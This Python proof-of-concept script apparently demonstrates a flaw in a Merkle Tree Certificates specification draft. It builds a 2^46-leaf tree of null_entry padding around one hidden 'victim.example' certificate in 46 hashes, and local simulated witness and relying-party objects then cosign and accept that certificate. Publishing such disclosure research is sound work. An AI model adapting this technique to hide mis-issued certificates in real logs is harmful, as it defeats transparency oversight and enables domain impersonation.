#!/usr/bin/env python3
"""PoC 09: 2^46-Leaf null_entry Haystack Constructed in 46 Hashes (<1 ms).

Demonstrates that because Section 5.2.1 / 5.4 allows arbitrary `null_entry`
padding at any index without rate or density limits:
- A malicious CA constructs a cryptographically valid 2^46-leaf Merkle tree
  (70,368,744,177,664 leaves: 2^46 - 1 identical `null_entry`s + 1 hidden
  `victim.example` cert at a secret index k) in only 46 interior SHA-256 hashes.
- A consistency-only Witness verifies the 46-hash (1,472-byte) consistency proof
  for `[k, k+1)` against `[0, 2^46)` in <1 ms and cosigns `[k, k+1)`.
- The Relying Party verifies the standalone `victim.example` cert (0-byte
  inclusion proof) and ACCEPTS it.
"""

from __future__ import annotations

import sys
import time

from der_x509 import LeafCertTemplate
from ed25519_pure import Ed25519KeyPair
from mtc09 import (
    CosignerKey,
    LocalPushWitness,
    LocalRelyingParty,
    MTCLogEntry,
    MTCProof,
    TrustAnchorID,
    hash_children,
    hash_leaf,
    sha256_hash,
)


def precompute_null_levels(height: int) -> list[bytes]:
    """One-time precomputation of uniform null_entry subtree hashes (46 SHA-256 calls)."""
    null_raw = MTCLogEntry.null_entry().encode()  # b"\x00\x00\x00\x00"
    levels = [hash_leaf(null_raw, sha256_hash)]
    for _ in range(height - 1):
        prev = levels[-1]
        levels.append(hash_children(prev, prev, sha256_hash))
    return levels


def build_null_haystack_root_and_proof(
    null_level_hashes: list[bytes], secret_index: int, victim_leaf_hash: bytes
) -> tuple[bytes, list[bytes], int]:
    """Compute root hash and [k, k+1) consistency proof for a 2^height tree in 46 hashes."""
    cur = victim_leaf_hash
    proof: list[bytes] = []
    for h, sib in enumerate(null_level_hashes):
        proof.append(sib)
        if (secret_index >> h) & 1:
            cur = hash_children(sib, cur, sha256_hash)
        else:
            cur = hash_children(cur, sib, sha256_hash)
    return cur, proof, len(null_level_hashes)


def run() -> dict:
    now = 1_796_000_000
    height = 46
    tree_size = 1 << height  # 70,368,744,177,664 leaves (fits in uint48!)
    secret_k = 0x2A7F_19C3_4D81  # arbitrary hidden index < 2^46

    ca_id = TrustAnchorID.parse("32473.9")
    w_id = TrustAnchorID.parse("32473.901")
    ca_kp = Ed25519KeyPair.deterministic("poc09-ca")
    w_kp = Ed25519KeyPair.deterministic("poc09-w1")

    ca_cosigner = CosignerKey(ca_id, ca_kp, role="ca")
    w_key = CosignerKey(w_id, w_kp, role="witness")
    witness = LocalPushWitness(w_key, {ca_id.to_bytes(): ca_kp.public_key})

    victim_tpl = LeafCertTemplate(
        ca_id.to_bytes(),
        Ed25519KeyPair.deterministic("poc09-victim").public_key,
        ["victim.example"],
        now - 60,
        now + 7 * 86400,
    )
    victim_entry = MTCLogEntry.tbs_cert_entry(
        victim_tpl.encode_tbs_log_entry_contents(sha256_hash)
    ).encode()
    victim_leaf_hash = hash_leaf(victim_entry, sha256_hash)

    # Measure exact wall time to precompute null levels + synthesize 2^46-leaf tree root & proof
    t_pre = time.perf_counter()
    null_levels = precompute_null_levels(height)
    t0 = time.perf_counter()
    haystack_root, cproof_46, root_hash_ops = build_null_haystack_root_and_proof(
        null_levels, secret_k, victim_leaf_hash
    )
    t_end = time.perf_counter()
    precompute_ms = (t0 - t_pre) * 1000.0
    build_ms = (t_end - t0) * 1000.0

    # Push 0 -> 2^46 checkpoint to Witness & request cosignature for [secret_k, secret_k+1)
    log1_id = ca_id.log_id(1)
    cp_ca_sig = ca_cosigner.sign_subtree(log1_id, 0, tree_size, haystack_root, timestamp=now)
    ok_push, msg_push, _ = witness.push_checkpoint(
        ca_id, 1, tree_size, haystack_root, [], cp_ca_sig, now, now
    )
    assert ok_push, msg_push

    t1 = time.perf_counter()
    ok_st, msg_st, w_sig = witness.cosign_subtree(
        ca_id, 1, secret_k, secret_k + 1, victim_leaf_hash, cproof_46
    )
    witness_verify_ms = (time.perf_counter() - t1) * 1000.0
    assert ok_st and w_sig is not None, msg_st

    ca_st_sig = ca_cosigner.sign_subtree(
        log1_id, secret_k, secret_k + 1, victim_leaf_hash, timestamp=0
    )
    proof = MTCProof.build(
        start=secret_k, end=secret_k + 1, inclusion_proof=[], signatures=[ca_st_sig, w_sig]
    )
    victim_cert_der = victim_tpl.encode_x509_certificate((1 << 48) | secret_k, proof.encode())

    rp = LocalRelyingParty(
        ca_id,
        ca_kp.public_key,
        {w_key.id_bytes: (w_id, w_key.public_key)},
        quorum_threshold=1,
    )
    rp_res = rp.verify_certificate(victim_cert_der, now=now + 1)
    assert rp_res.ok and rp_res.dns_names == ["victim.example"]

    return {
        "poc": "PoC 09: 2^46-Leaf null_entry Haystack",
        "tree_size": f"2^46 ({tree_size:,} leaves)",
        "secret_index": f"0x{secret_k:012x}",
        "haystack_root": haystack_root.hex()[:16] + "..",
        "precompute_sha256_calls": len(null_levels),
        "precompute_ms": round(precompute_ms, 3),
        "per_tree_sha256_calls": root_hash_ops,
        "per_tree_build_ms": round(build_ms, 3),
        "consistency_proof_hashes": len(cproof_46),
        "consistency_proof_bytes": len(cproof_46) * 32,
        "witness_verify_and_sign_ms": round(witness_verify_ms, 3),
        "cert_inclusion_proof_bytes": len(proof.inclusion_proof) * 32,
        "rp_accepts_hidden_cert": rp_res.ok,
    }


def main() -> int:
    res = run()
    print(f"[PASS] {res['poc']}")
    for k, v in res.items():
        if k != "poc":
            print(f"  {k}: {v}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
